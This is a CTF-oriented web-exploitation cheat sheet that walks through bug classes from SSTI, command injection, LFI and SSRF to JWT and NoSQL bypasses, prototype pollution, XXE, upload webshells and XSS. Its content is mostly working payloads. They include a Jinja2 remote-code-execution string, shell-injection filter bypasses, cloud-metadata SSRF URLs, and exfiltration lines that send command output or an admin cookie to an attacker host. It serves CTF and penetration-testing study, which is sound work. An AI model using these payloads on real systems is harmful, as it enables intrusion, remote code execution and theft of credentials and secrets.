# Web bug classes — detect → confirm → exploit → read flag

For each: the probe that *detects* it, the diff that *confirms* it, how to *exploit*, and how to get the *flag*. SQLi has its own file (`sqli.md`).

---

## SSTI (Server-Side Template Injection)
- **Detect:** input reflected into a page. Send `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`.
- **Confirm/engine:** `49` from `{{7*7}}` and error from `{{7*'7'}}` ⇒ **Jinja2**. `${7*7}`→`49` ⇒ Freemarker/Spring EL. `#{7*7}` ⇒ Ruby/Thymeleaf. `<%= %>` ⇒ ERB.
- **Exploit (Jinja2 → RCE):**
  ```
  {{ cycler.__init__.__globals__.os.popen('cat /flag*').read() }}
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
  {{ get_flashed_messages.__globals__.__builtins__.open('/flag').read() }}
  ```
- **Flag:** usually `/flag`, `/flag.txt`, an env var (`{{ ...os.environ }}`), or app config (`{{ config }}` in Flask dumps SECRET_KEY etc).

## Command injection
- **Detect:** input reaches a shell (ping, dns lookup, converter, filename). Append `; id`, `| id`, `$(id)`, `` `id` ``, `%0aid`.
- **Confirm:** blind? use time (`; sleep 5`) or OOB (`; curl http://you/$(id|base64)`).
- **Exploit/flag:** `; cat /flag*`. Filtered spaces → `${IFS}`. Filtered slashes → `${PATH:0:1}`. Filtered keywords → `c''at /fl''ag`.

## LFI / path traversal
- **Detect:** a param names a file (`?page=`, `?file=`, `?lang=`). Try `../../../../etc/passwd`, `....//`, encoded `%2e%2e%2f`.
- **PHP wrappers:** `php://filter/convert.base64-encode/resource=index.php` (leak source), `data://`, `expect://`, `php://input` (RCE via POST).
- **Flag:** `/flag`, app source (find the real query/secret), `/proc/self/environ`.

## SSRF
- **Detect:** app fetches a URL you supply (webhook, image proxy, pdf, url preview).
- **Exploit:** `http://127.0.0.1:<port>/`, cloud metadata `http://169.254.169.254/latest/meta-data/`, `http://[::1]`, `http://localhost`. Bypass filters: decimal IP `http://2130706433/`, `http://127.0.0.1.nip.io`, redirects, `file://`, `gopher://` for raw TCP.
- **Flag:** internal admin service, metadata creds, `file:///flag`.
- **Layered filters (front-end validator + back-end fetcher): attack in this order, don't jump to rebinding.**
  1. **Raw literal loopback to the SINK.** Many "SSRF guards" have an IP-literal fast-path — e.g. Python `try: ipaddress.ip_address(host); return True`. So `http://127.0.0.1:port/`, `http://[::1]/`, `http://[::ffff:7f00:1]/` (=127.0.0.1) sail past *before* any DNS/TTL/rebind check. Try this first.
  2. **HPP / parser desync between the hops.** If a front-end forwards the RAW query string to a back-end, exploit duplicate-param precedence: PHP `$_GET`=last, Werkzeug/Flask & Express/`qs`=first. Send `url=<internal>&url=http://example.com/` — the validator sees the clean public URL (passes private-IP, 200, even `{}`/blocklist checks), the fetcher uses the internal one. This defeats the outer filter entirely, so the inner service's anti-rebinding defenses (`TTL>=40`, `gethostbyname` range checks) become irrelevant.
  3. Alternate encodings (decimal/hex/octal IP, `::ffff:` mapped) — but note these often FAIL a Python `ipaddress`-based inner check (it rejects `2130706433`/`0x7f...` as strings) and force a DNS lookup.
  4. **DNS rebinding — last resort only**, when the sink itself resolves a hostname, rejects literals, and there's no upstream desync. Needs multi-A `[public,127.0.0.1]` at TTL≥ the app's `min_ttl` (public services like `1u.ms` only give TTL 0 → run your own authoritative server).
- **PHP `parse_url` comma/host-desync when the guard is END-anchored regex on the host.** If the code does `filter_var($u,FILTER_VALIDATE_URL)` + `preg_match('/allowed\.com$/', parse_url($u)['host'])` and then hands **only** `parse_url['host']` to curl (`CURLOPT_URL = host`, no scheme/path), use `0://127.0.0.1:80,allowed.com:/`. `parse_url` keeps the whole `127.0.0.1:80,allowed.com` as `host` (suffix regex MATCHES), but curl — given a bare host with no scheme — defaults to `http://` and dials the **leading** `127.0.0.1`, discarding the `,allowed.com` cruft. A junk scheme like `0://` still passes `FILTER_VALIDATE_URL`. Parser disagreement = connection to your target, regex sees the allowed suffix. (HTB interstellar.)
- **SSRF that forwards your session cookie + a controllable POST body is an auth-context pivot.** When `communicate.php`-style code copies `Cookie: PHPSESSID=<yours>` and `http_build_query($_POST['data'])` into the curl request, you can hit a `REMOTE_ADDR==127.0.0.1`-gated feature (e.g. an admin/edit action) **as yourself** — no cred theft. Use it to reach a localhost-only write path that feeds a *second-order* injection when the direct input path is filtered. (HTB interstellar: register filters name to `[a-zA-Z0-9]`, but SSRF→`editName` sets it unfiltered → 2nd-order SQLi in a `CONCAT`+`PREPARE`+`EXECUTE` stored proc → `UNION ... INTO OUTFILE` webshell, needed because the flag file has a random name.)
- **check_equiv / "final URL must equal submitted URL"** anti-redirect guards: don't fight them with redirects — make the submitted host *itself* the target (literal loopback via 1–2 above). A screenshot/pdf SSRF usually renders regardless of HTTP status, so any path works as long as `current_url == url`.

## Python str.format() injection (config/secret leak)
- **Detect:** user-controlled data flows into `"...{...}...".format(x=obj)` (or `str.format_map`, `'{}'.format(...)` on attacker text). Classic in log/report builders that `.format()` a joined string of DB rows.
- **Reach objects:** the format grammar allows attribute + index access on the *named* args: `{x.__globals__[app].config[SECRET_KEY]}` — indices are bare strings (no quotes). From any function's `__globals__` you reach module-level `app`, then `app.config['SECRET_KEY']`, `os.environ`, etc.
- **Flag / pivot:** leak Flask `SECRET_KEY` → forge session/JWT; leak `os.environ`; read module globals. (Unlike SSTI you can't call functions with args, so it's a *read* primitive, not RCE.)
- **Getting `{}` past a filter:** if a front-end blocks `[{}]`, smuggle via HPP (see SSRF above) or URL-encode `%7B`/`%7D` where only the back-end decodes. (HTB Offlinea: `{logify.__globals__[app].config[SECRET_KEY]}` planted into a SQLite `history` row, substituted when `/logs` did `joined.format(logify=logify)`, exfiltrated via the screenshot PDF.)

## JWT with leaked/guessable HS256 key
- Flask `SECRET_KEY = os.urandom(32).hex()` is a **64-char hex STRING** — sign with the hex string's bytes as-is (`jwt.encode(payload, hexstr, 'HS256')`), do NOT `bytes.fromhex` it.
- Watch flawed gate logic: `if not data.get('is_admin') and data.get('username')=='bartender'` is bypassed by *either* `is_admin:true` *or* any other username — set `{"is_admin":true}`.

## NoSQL injection (Mongo)
- **Detect:** JSON login/search. Send `{"user":{"$ne":null},"pass":{"$ne":null}}`, `{"$gt":""}`.
- **Auth bypass:** `$ne`/`$gt`/`$regex`. Blind extraction with `$regex` char-by-char.
- **In query string:** `user[$ne]=x&pass[$ne]=x`.

## Server-side prototype pollution (Node / Mongoose)
- **Detect:** an update/merge endpoint feeds user JSON straight into a sink — Mongoose `findByIdAndUpdate(id, req.body)`, `Object.assign`, `_.merge`, `lodash.set`. Mongoose <7.3.4/<6.11.3 = CVE-2023-3696.
- **Reach the proto:** a plain `"__proto__"` body key is often dropped (schema `strict:true`). Use the MongoDB **`$rename`** operator instead: seed a field's value, then `$rename:{ field: "__proto__.path.to.prop" }`. Mixing `$rename` with the required `noteId` plain field is fine — strict-mode strips the unknown field.
- **Gadgets (pick by what the app does next):**
  - **EJS present** → classic RCE: pollute `outputFunctionName`/`escapeFunction` (the CVE-2023-3696 PoC).
  - **No template engine, flag gated on loopback** → pollute the socket peername: `Object.prototype._peername = {address:"127.0.0.1", family:"IPv4"}`. Node derives `req.socket.remoteAddress`/`req.connection.remoteAddress` from `_peername`, so a `remoteAddress==='127.0.0.1'` gate now passes — no RCE/SSRF needed. (HTB Secure Notes.)
  - Other sinks: polluted `Object.prototype` props consumed by later `child_process`/`require`/option merges.
- **Tell:** "flag served only to 127.0.0.1 + no SSRF/fetch endpoint" ⇒ look for a socket-property pollution gadget, not RCE.

## XXE
- **Detect:** app parses XML (upload, SOAP, SVG, docx).
- **Exploit:**
  ```xml
  <!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///flag">]><r>&xxe;</r>
  ```
  Blind/OOB via external DTD + parameter entities. `php://filter` inside SYSTEM to leak binary/source.

## IDOR / BOLA
- **Detect:** object id in URL/body/cookie (`/order/1043`, `{"user_id":7}`).
- **Exploit:** increment/decrement, swap to another user's id, change your id in a JSON body the server trusts. Try UUIDs from other responses. Check every state-changing endpoint too.
- **Flag:** another user's/admin's object, id `1` or `0`, negative ids.

## Auth / JWT bypass
- **JWT `alg:none`:** strip signature, set header `{"alg":"none"}`.
- **alg confusion (RS256→HS256):** sign with the public key as HMAC secret.
- **Weak secret:** crack HS256 with `hashcat -m 16500` / a wordlist.
- **Claims:** flip `role`/`admin`/`user`/`is_admin`. `kid` path traversal / SQLi.
- Also: response-based logic (client trusts a `success:false` you can flip), password reset token leaks, OTP brute/race.

## Mass assignment
- Add fields the form didn't show: `{"username":"x","isAdmin":true}`, `role=admin`. Diff the object schema (often from a GET) against what the POST accepts.

## Insecure deserialization
- **PHP:** `unserialize` of user data → POP chain / magic methods. Look for `O:` gadgets.
- **Python:** `pickle.loads` → `__reduce__` RCE. **Node:** `node-serialize` IIFE. **Java:** ysoserial gadget chains.

## File upload → shell
- Bypass extension: `.php.jpg`, `.phtml`, `.pHp`, null byte (old), double extension, `.htaccess` to remap.
- Bypass content check: valid magic bytes + trailing code (polyglot GIF89a + `<?php`).
- Bypass type: forge `Content-Type: image/png`.

## XSS-to-flag (when admin bot visits)
- Steal admin cookie: `<script>fetch('//you/'+document.cookie)</script>`. CSP present? look for a bypass (JSONP endpoint, `unsafe-inline`, dangling markup). Flag often in the bot's cookie or an admin-only page the bot can reach.

## Info leak (check FIRST — free)
`robots.txt`, `/.git/` (dump with git-dumper), `/.svn/`, `*.bak` / `*~` / `.swp` of `index.php`/`app.py`, `.js.map` source maps, HTML comments, verbose stack traces, `/server-status`, exposed `.env`.

## SSRF bypass: host allow-list + "redirects enabled" = same-origin open redirect
When the fetcher validates the *host* of the submitted URL BEFORE the transport client runs,
AND redirects stay enabled (common "vendor compatibility" excuse), the bypass is an
open-redirect on an ALLOWED host. Point the fetcher at `https://TARGET/out?next=http://127.0.0.1:9001/`
— the policy sees the allowed target host and passes; the redirect-enabled client then follows
the 30x to loopback. The redirect location is NOT re-validated. Look for the redirect endpoint
in static JS (`/out?next=`, `/redirect?url=`, `/go?to=`) — challenges often leak it there.
Order of attack: (1) literal loopback `127.0.0.1`/`[::1]` first, (2) same-origin open-redirect,
(3) HPP/desync, (4) alt IP encodings, (5) DNS rebinding LAST. If direct loopback returns
"non-public destinations are blocked" but an open-redirect exists, jump straight to (2).
